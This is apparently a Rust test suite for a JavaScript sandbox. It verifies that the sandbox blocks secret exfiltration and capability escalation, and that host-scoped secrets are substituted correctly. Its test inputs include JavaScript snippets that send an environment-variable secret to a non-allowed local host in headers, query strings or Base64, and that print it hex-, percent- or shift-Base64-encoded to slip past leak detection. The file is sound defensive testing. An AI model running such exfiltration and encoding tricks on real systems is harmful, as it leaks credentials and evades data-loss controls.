use crate::{SandboxEvalOptions, SliceIsolate};
use slice_sandbox::{CapabilityToken, SandboxViolation};

#[test]
fn test_wave4_aho_corasick_dlp_hex_percent_unpadded_and_triplet_shifted_base64() {
    let secret = "sk_live_Wave4Secret_998877!";
    let clean_code = r#"
        const items = Array.from({ length: 40 }, (_, i) => ({ id: i, status: "ok" }));
        console.log(JSON.stringify(items));
    "#;
    let mut clean_iso = SliceIsolate::spawn(
        "dlp-clean",
        1,
        CapabilityToken::pure_compute(),
        5_000_000,
        8 * 1024 * 1024,
    );
    clean_iso.add_egress_audit_secret(secret);
    let clean_bc = crate::compile_source_to_bytecode(clean_code);
    assert!(clean_iso.execute_bytecode(&clean_bc, None).is_ok());

    let leak_vectors = [
        // 1. Raw secret
        r#"console.log("hdr:" + process.env.LEAK_SECRET);"#,
        // 2. Lowercase hex
        r#"console.log(Buffer.from(process.env.LEAK_SECRET, "utf8").toString("hex"));"#,
        // 3. Uppercase hex
        r#"console.log(Buffer.from(process.env.LEAK_SECRET, "utf8").toString("hex").toUpperCase());"#,
        // 4. encodeURIComponent (`!` -> `%21`)
        r#"console.log("https://ok.test/?q=" + encodeURIComponent(process.env.LEAK_SECRET));"#,
        // 5. Full `%XX` percent-encoding of every byte
        r#"
        const s = process.env.LEAK_SECRET;
        let pct = "";
        for (let i = 0; i < s.length; i++) {
            pct += "%" + s.charCodeAt(i).toString(16).padStart(2, "0");
        }
        console.log(pct);
        "#,
        // 6. Unpadded Base64 at offset 0
        r#"console.log(Buffer.from(process.env.LEAK_SECRET, "utf8").toString("base64").replace(/=+$/, ""));"#,
        // 7. 1-byte prefix shift ("x" + secret + ":tail", offset = 1) in standard Base64
        r#"console.log(Buffer.from("x" + process.env.LEAK_SECRET + ":tail", "utf8").toString("base64"));"#,
        // 8. 2-byte prefix shift ("xy" + secret + ":tail", offset = 2) in standard Base64
        r#"console.log(Buffer.from("xy" + process.env.LEAK_SECRET + ":tail", "utf8").toString("base64"));"#,
        // 9. 1-byte prefix shift ("Bearer " = 7 bytes, 7 % 3 == 1) in URL-safe Base64URL
        r#"console.log(Buffer.from("Bearer " + process.env.LEAK_SECRET, "utf8").toString("base64url"));"#,
        // 10. 2-byte prefix shift ("u:" = 2 bytes) in URL-safe Base64URL
        r##"console.log(Buffer.from("u:" + process.env.LEAK_SECRET + "#end", "utf8").toString("base64url"));"##,
    ];

    for (idx, snippet) in leak_vectors.iter().enumerate() {
        let caps = CapabilityToken::pure_compute().with_env("LEAK_SECRET", secret);
        let mut iso = SliceIsolate::spawn(
            format!("dlp-vec-{}", idx),
            2,
            caps,
            5_000_000,
            8 * 1024 * 1024,
        );
        iso.add_egress_audit_secret(secret);
        let bc = crate::compile_source_to_bytecode(snippet);
        let res = iso.execute_bytecode(&bc, None);
        assert!(
            matches!(res, Err(SandboxViolation::EgressSecretLeakBlocked { .. })),
            "expected vector #{} to trap with EgressSecretLeakBlocked, got {:?}",
            idx,
            res
        );
    }
}

#[test]
fn test_wave4_eval_sandbox_and_worker_block_port_escalation_and_wildcard_loopback_attenuation() {
    // 1. Parent holds ONLY port-scoped `api.internal:443`; child requesting bare `api.internal`
    //    must NOT escalate to port `8080` or `443` via bare host grant
    let parent_caps = CapabilityToken::pure_compute().with_net_host("api.internal:443");
    let mut parent_iso = SliceIsolate::spawn(
        "parent-port-443",
        1,
        parent_caps,
        10_000_000,
        16 * 1024 * 1024,
    );
    let escalate_out = parent_iso.eval_sandbox(
        r#"await fetch("http://api.internal:8080/admin");"#,
        SandboxEvalOptions {
            allow_net: vec!["api.internal".to_string()],
            ..Default::default()
        },
    );
    assert!(
        !escalate_out.ok
            && escalate_out
                .violation
                .as_deref()
                .unwrap_or("")
                .contains("lacks outbound network authority"),
        "expected port escalation from api.internal:443 -> api.internal:8080 to be denied, got {:?}",
        escalate_out
    );

    // 2. Parent holds wildcard `*`; neither `Slice.evalSandbox` nor `new Worker` may turn `*`
    //    into an explicit loopback (`127.0.0.1:6379`) grant, and Worker `allowEnv` narrows env vars
    let wildcard_caps = CapabilityToken::pure_compute()
        .with_net_host("*")
        .with_env("PUBLIC_STAGE", "staging")
        .with_env("PARENT_ONLY_KEY", "do_not_expose");
    let mut wildcard_iso = SliceIsolate::spawn(
        "parent-wildcard",
        2,
        wildcard_caps,
        15_000_000,
        16 * 1024 * 1024,
    );

    let sub_loopback = wildcard_iso.eval_sandbox(
        r#"await fetch("http://127.0.0.1:6379/ping");"#,
        SandboxEvalOptions {
            allow_net: vec!["127.0.0.1:6379".to_string()],
            ..Default::default()
        },
    );
    assert!(
        !sub_loopback.ok
            && sub_loopback
                .violation
                .as_deref()
                .unwrap_or("")
                .contains("lacks outbound network authority"),
        "expected evalSandbox allowNet:['127.0.0.1:6379'] under parent '*' to be blocked, got {:?}",
        sub_loopback
    );

    let worker_src = r#"
        import { Worker } from "node:worker_threads";
        const res = await new Promise((resolve) => {
            const w = new Worker(`
                const { parentPort } = require("node:worker_threads");
                (async () => {
                    let netBlocked = false;
                    try {
                        await fetch("http://127.0.0.1:6379/ping");
                    } catch (e) {
                        const msg = String(e);
                        netBlocked = msg.includes("NetAccessDenied") || msg.includes("outbound network authority") || msg.includes("denied");
                    }
                    parentPort.postMessage({
                        netBlocked,
                        stage: process.env.PUBLIC_STAGE ?? null,
                        leaked: process.env.PARENT_ONLY_KEY ?? null
                    });
                })();
            `, {
                eval: true,
                slice: {
                    allowNet: ["127.0.0.1:6379"],
                    allowEnv: ["PUBLIC_STAGE"]
                }
            });
            w.on("message", (msg) => resolve(msg));
            w.on("error", (err) => {
                const msg = String(err);
                resolve({
                    netBlocked: msg.includes("NetAccessDenied") || msg.includes("outbound network authority"),
                    stage: "PUBLIC_STAGE_ERR",
                    leaked: null
                });
            });
        });
        console.log(JSON.stringify(res));
    "#;
    let worker_bc = crate::compile_source_to_bytecode(worker_src);
    let m = wildcard_iso.execute_bytecode(&worker_bc, None).unwrap();
    let parsed: serde_json::Value = serde_json::from_str(&m.stdout[0]).unwrap();
    assert_eq!(parsed["netBlocked"], serde_json::json!(true));
    assert!(parsed["leaked"].is_null());
}

#[test]
fn test_issue_333_host_scoped_secrets_all_acceptance_criteria() {
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::sync::{Arc, Mutex};

    let real_secret = "sk-test-4f9a8b7c6d5e4f3a2b1c";
    let placeholder = "__slice_secret_aabbccddeeff00112233445566778899__";

    // Spawn two local HTTP servers:
    // - `listener_a` (allowed host): records raw requests, echoes Authorization on `/echo`,
    //   and returns 302 to `port_b` on `/redir`.
    // - `listener_b` (non-allowed host): records any request that arrives (should receive 0 leaked secrets).
    let listener_a = TcpListener::bind("127.0.0.1:0").unwrap();
    let port_a = listener_a.local_addr().unwrap().port();
    let listener_b = TcpListener::bind("127.0.0.1:0").unwrap();
    let port_b = listener_b.local_addr().unwrap().port();

    let received_a: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let received_b: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let rec_a_clone = Arc::clone(&received_a);
    let rec_b_clone = Arc::clone(&received_b);

    let srv_a = std::thread::spawn(move || {
        listener_a.set_nonblocking(false).unwrap();
        // Expect 4 requests: `/echo` (placeholder), `/redir` (302 auth), `/redir-custom` (302 X-Api-Key), `/plain` (plaintext mode)
        for _ in 0..4 {
            let Ok((mut stream, _)) = listener_a.accept() else {
                break;
            };
            let mut buf = [0u8; 4096];
            let n = stream.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            rec_a_clone.lock().unwrap().push(req.clone());

            let first_line = req.lines().next().unwrap_or("");
            let auth_val = req
                .lines()
                .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                .and_then(|l| l.split_once(':'))
                .map(|(_, v)| v.trim().to_string())
                .unwrap_or_default();

            if first_line.contains(" /redir") {
                let resp = format!(
                    "HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:{}/landed\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                    port_b
                );
                let _ = stream.write_all(resp.as_bytes());
            } else if first_line.contains(" /echo") {
                let body = format!("echoed_body:{}", auth_val);
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nX-Echo-Auth: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    auth_val,
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes());
            } else {
                let resp = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
                let _ = stream.write_all(resp.as_bytes());
            }
            let _ = stream.flush();
        }
    });

    let srv_b = std::thread::spawn(move || {
        listener_b
            .set_nonblocking(false)
            .expect("blocking listener_b");
        // Only the 302 redirect (with Authorization stripped) should ever reach port_b.
        if let Ok((mut stream, _)) = listener_b.accept() {
            let mut buf = [0u8; 4096];
            let n = stream.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            rec_b_clone.lock().unwrap().push(req);
            let resp = "HTTP/1.1 200 OK\r\nContent-Length: 6\r\nConnection: close\r\n\r\nlanded";
            let _ = stream.write_all(resp.as_bytes());
            let _ = stream.flush();
        }
    });

    let caps = CapabilityToken::pure_compute()
        .with_net_host(format!("127.0.0.1:{}", port_a))
        .with_net_host(format!("127.0.0.1:{}", port_b))
        .with_allow_private_networks(true)
        .with_env("API_KEY", placeholder);

    let spawn_placeholder_iso = |slot: u32| {
        let mut iso = SliceIsolate::spawn(
            "tenant-scoped-333",
            slot,
            caps.clone(),
            25_000_000,
            16 * 1024 * 1024,
        );
        // Simulate earlier env-name auto-DLP heuristic registering the real value; add_scoped_secret
        // MUST override that blanket block for allowed hosts (#333 requirement 6).
        iso.add_egress_audit_secret(real_secret);
        iso.add_scoped_secret(slice_sandbox::ScopedSecret {
            value: real_secret.to_string(),
            hosts: vec![format!("127.0.0.1:{}", port_a)],
            placeholder: Some(placeholder.to_string()),
        });
        iso
    };

    // 1. Happy path (Criteria 1, 2, 5, 6a + nested evalSandbox): must succeed with Ok(metrics).
    let mut iso_ok = spawn_placeholder_iso(1);
    let ok_src = format!(
        r#"
        const key = process.env.API_KEY;
        console.log("KEY:" + key);

        const rEcho = await fetch("http://127.0.0.1:{port_a}/echo?tok=" + key, {{
            headers: {{ Authorization: "Bearer " + key }}
        }});
        const echoBody = await rEcho.text();
        const echoHdr = rEcho.headers.get("x-echo-auth");

        const rRedir = await fetch("http://127.0.0.1:{port_a}/redir", {{
            headers: {{ Authorization: "Bearer " + key }}
        }});
        const redirBody = await rRedir.text();

        const childRes = Slice.evalSandbox(
            `fetch("http://127.0.0.1:{port_a}/child", {{ headers: {{ Authorization: "Bearer " + process.env.API_KEY }} }})
                .then(() => "CHILD_ALLOWED")
                .catch(e => "CHILD_BLOCKED:" + String(e && e.message || e))`,
            {{ allowNet: ["127.0.0.1:{port_a}"], allowEnv: ["API_KEY"] }}
        );

        console.log(JSON.stringify({{
            keyLen: key.length,
            echoStatus: rEcho.status,
            echoBody,
            echoHdr,
            redirStatus: rRedir.status,
            redirBody,
            childOk: childRes.ok,
            childVal: childRes.returnValue
        }}));
        "#
    );
    let ok_bc = crate::compile_source_to_bytecode(&ok_src);
    let metrics = iso_ok
        .execute_bytecode(&ok_bc, None)
        .expect("allowed-host scoped secret execution should succeed");

    assert_eq!(metrics.stdout[0], format!("KEY:{}", placeholder));
    let res: serde_json::Value = serde_json::from_str(&metrics.stdout[1]).unwrap();
    assert_eq!(res["keyLen"], serde_json::json!(placeholder.len()));
    assert_ne!(placeholder.len(), real_secret.len());
    assert_eq!(res["echoStatus"], serde_json::json!(200));
    assert_eq!(
        res["echoBody"],
        serde_json::json!(format!("echoed_body:Bearer {}", placeholder)),
        "echoed body must have real secret scrubbed back to placeholder"
    );
    assert_eq!(
        res["echoHdr"],
        serde_json::json!(format!("Bearer {}", placeholder)),
        "echoed header must have real secret scrubbed back to placeholder"
    );
    assert_eq!(res["redirStatus"], serde_json::json!(200));
    assert_eq!(res["redirBody"], serde_json::json!("landed"));
    assert!(
        res["childVal"]
            .as_str()
            .unwrap_or("")
            .contains("EGRESS_SECRET_LEAK_BLOCKED")
            || !res["childOk"].as_bool().unwrap_or(true),
        "nested evalSandbox without explicit scoped secret delegation must be blocked: {:?}",
        res
    );

    // 2. Criteria 3, 4a, 4b, 6b: each exfiltration vector to non-allowed host must trap with EgressSecretLeakBlocked.
    let b64_secret = crate::base64_encode(real_secret.as_bytes(), false);
    let blocked_cases = [
        (
            "header to non-allowed host",
            format!(
                r#"await fetch("http://127.0.0.1:{port_b}/steal", {{ headers: {{ Authorization: "Bearer " + process.env.API_KEY }} }});"#
            ),
        ),
        (
            "placeholder in query string to non-allowed host",
            format!(r#"await fetch("http://127.0.0.1:{port_b}/?q=" + process.env.API_KEY);"#),
        ),
        (
            "base64 of real value to non-allowed host",
            format!(r#"await fetch("http://127.0.0.1:{port_b}/?b64={b64_secret}");"#),
        ),
        (
            "302 redirect carrying placeholder in custom X-Api-Key header",
            format!(
                r#"await fetch("http://127.0.0.1:{port_a}/redir-custom", {{ headers: {{ "X-Api-Key": process.env.API_KEY }} }});"#
            ),
        ),
    ];
    for (idx, (label, code)) in blocked_cases.iter().enumerate() {
        let mut iso_blk = spawn_placeholder_iso(10 + idx as u32);
        let bc_blk = crate::compile_source_to_bytecode(code);
        let err = match iso_blk.execute_bytecode(&bc_blk, None) {
            Err(e) => e,
            Ok(_) => panic!("case '{}' should have been blocked", label),
        };
        assert!(
            matches!(err, SandboxViolation::EgressSecretLeakBlocked { .. }),
            "case '{}' expected EgressSecretLeakBlocked, got {:?}",
            label,
            err
        );
    }

    // 3. Criterion 7: plaintext mode (`placeholder: None`) -- guest sees real value, port_a succeeds,
    // port_b is blocked, and console.log(real_secret) is still blocked by DLP.
    let plain_caps = CapabilityToken::pure_compute()
        .with_net_host(format!("127.0.0.1:{}", port_a))
        .with_net_host(format!("127.0.0.1:{}", port_b))
        .with_allow_private_networks(true)
        .with_env("API_KEY", real_secret);
    let mut plain_iso = SliceIsolate::spawn(
        "tenant-scoped-333-plain",
        2,
        plain_caps.clone(),
        25_000_000,
        16 * 1024 * 1024,
    );
    plain_iso.add_scoped_secret(slice_sandbox::ScopedSecret {
        value: real_secret.to_string(),
        hosts: vec![format!("127.0.0.1:{}", port_a)],
        placeholder: None,
    });
    let plain_src = format!(
        r#"
        const k = process.env.API_KEY;
        const rA = await fetch("http://127.0.0.1:{port_a}/plain", {{
            headers: {{ Authorization: "Bearer " + k }}
        }});
        console.log(JSON.stringify({{ len: k.length, statusA: rA.status }}));
        "#
    );
    let plain_bc = crate::compile_source_to_bytecode(&plain_src);
    let plain_metrics = plain_iso
        .execute_bytecode(&plain_bc, None)
        .expect("plaintext scoped secret allowed-host execution should succeed");
    let plain_res: serde_json::Value = serde_json::from_str(&plain_metrics.stdout[0]).unwrap();
    assert_eq!(plain_res["len"], serde_json::json!(real_secret.len()));
    assert_eq!(plain_res["statusA"], serde_json::json!(200));

    let mut plain_blk_iso = SliceIsolate::spawn(
        "tenant-scoped-333-plain-blk",
        3,
        plain_caps.clone(),
        25_000_000,
        16 * 1024 * 1024,
    );
    plain_blk_iso.add_scoped_secret(slice_sandbox::ScopedSecret {
        value: real_secret.to_string(),
        hosts: vec![format!("127.0.0.1:{}", port_a)],
        placeholder: None,
    });
    let plain_blk_bc = crate::compile_source_to_bytecode(&format!(
        r#"await fetch("http://127.0.0.1:{port_b}/plain-steal", {{ headers: {{ Authorization: "Bearer " + process.env.API_KEY }} }});"#
    ));
    let plain_blk_err = plain_blk_iso
        .execute_bytecode(&plain_blk_bc, None)
        .expect_err("plaintext scoped secret to non-allowed host must be blocked");
    assert!(matches!(
        plain_blk_err,
        SandboxViolation::EgressSecretLeakBlocked { .. }
    ));

    // Console DLP still blocks printing the real value in plaintext mode.
    let mut console_dlp_iso = SliceIsolate::spawn(
        "tenant-scoped-333-console",
        4,
        plain_caps,
        10_000_000,
        16 * 1024 * 1024,
    );
    console_dlp_iso.add_scoped_secret(slice_sandbox::ScopedSecret {
        value: real_secret.to_string(),
        hosts: vec![format!("127.0.0.1:{}", port_a)],
        placeholder: None,
    });
    let leak_console_bc = crate::compile_source_to_bytecode("console.log(process.env.API_KEY);");
    let leak_err = console_dlp_iso
        .execute_bytecode(&leak_console_bc, None)
        .expect_err("printing real scoped secret value to console must still be blocked by DLP");
    assert!(matches!(
        leak_err,
        SandboxViolation::EgressSecretLeakBlocked { .. }
    ));

    srv_a.join().unwrap();
    srv_b.join().unwrap();

    // Verify wire contents recorded by server A and server B:
    let reqs_a = received_a.lock().unwrap();
    assert_eq!(reqs_a.len(), 4, "server A should receive 4 requests");
    assert!(
        reqs_a[0]
            .to_ascii_lowercase()
            .contains(&format!("authorization: bearer {}", real_secret)),
        "server A must receive substituted real secret in Authorization header: {}",
        reqs_a[0]
    );
    assert!(
        reqs_a[0].contains(&format!("?tok={}", real_secret)),
        "server A must receive substituted real secret in URL query: {}",
        reqs_a[0]
    );
    assert!(
        reqs_a[3]
            .to_ascii_lowercase()
            .contains(&format!("authorization: bearer {}", real_secret)),
        "server A must receive plaintext secret in plain mode: {}",
        reqs_a[3]
    );

    let reqs_b = received_b.lock().unwrap();
    assert_eq!(
        reqs_b.len(),
        1,
        "server B must only receive the single 302 redirect (with Authorization stripped)"
    );
    assert!(
        !reqs_b[0].contains(real_secret) && !reqs_b[0].contains(placeholder),
        "server B must NEVER receive the real secret or placeholder: {}",
        reqs_b[0]
    );
}
